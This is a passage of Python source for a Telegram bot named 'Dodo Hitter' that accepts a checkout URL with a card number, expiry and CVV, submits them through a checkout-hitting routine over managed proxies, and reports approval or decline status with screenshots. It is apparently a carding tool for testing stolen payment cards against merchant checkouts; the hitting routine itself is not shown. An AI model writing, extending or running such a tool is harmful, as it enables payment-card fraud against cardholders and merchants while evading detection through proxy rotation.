bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")

def format_result(res: Dict[str, Any]) -> str:
    status = res.get("status", "ERROR")
    mode = res.get("mode", "?")
    identity = res.get("identity", {})
    email = identity.get("email", "—")
    err = res.get("error") or res.get("snippet") or ""
    proxy = res.get("proxy", "None")
    lines = [f"<b>{status}</b> | <code>{mode}</code>", f"Email: <code>{email}</code>"]
    if err:
        lines.append(f"Info: {err[:180]}")
    lines.append(f"Proxy: <code>{proxy[:40] if proxy else 'Direct'}</code>")
    return "\n".join(lines)

@bot.message_handler(commands=["start", "help"])
def cmd_start(message: Message):
    bot.reply_to(message, "Dodo Hitter — Final Hardened\n\nSend checkout URL + card + exp + cvv")

@bot.message_handler(commands=["proxy"])
def cmd_proxy(message: Message):
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        bot.reply_to(message, f"Proxies: {len(load_proxies())}")
        return
    action = parts[1].strip()
    if action.startswith("add "):
        url = action[4:].strip()
        proxies = load_proxies()
        if url not in proxies:
            proxies.append(url)
            save_proxies(proxies)
        bot.reply_to(message, f"Added. Total: {len(proxies)}")
    elif action == "clear":
        save_proxies([])
        bot.reply_to(message, "Cleared.")

@bot.message_handler(func=lambda m: True)
def handle_message(message: Message):
    text = message.text or ""
    data, err = parse_message(text)
    if err:
        bot.reply_to(message, f"Parse error: {err}")
        return

    status_msg = bot.reply_to(message, f"Hitting ... {data['card'][-4:]}")

    def _run():
        return asyncio.run(hit_checkout(data))

    def _callback(fut):
        try:
            res = fut.result()
            text_out = format_result(res)
            try:
                bot.edit_message_text(text_out, message.chat.id, status_msg.message_id)
            except Exception:
                try:
                    bot.send_message(message.chat.id, text_out)
                except Exception:
                    pass
            if res.get("screenshot_b64") and res.get("status") in ("ERROR", "DECLINED", "UNKNOWN"):
                try:
                    import io
                    img = base64.b64decode(res["screenshot_b64"])
                    bot.send_photo(message.chat.id, io.BytesIO(img), caption=f"{res.get('status')} | {res.get('mode')}")
                except Exception:
                    pass
        except Exception as e:
            try:
                bot.edit_message_text(f"ERROR: {str(e)[:140]}", message.chat.id, status_msg.message_id)
            except Exception:
                pass

    fut = executor.submit(_run)
    fut.add_done_callback(_callback)

if __name__ == "__main__":
    log.info("Dodo Hitter bot starting (FINAL HARDENED)...")
    bot.infinity_polling(timeout=60, long_polling_timeout=30)
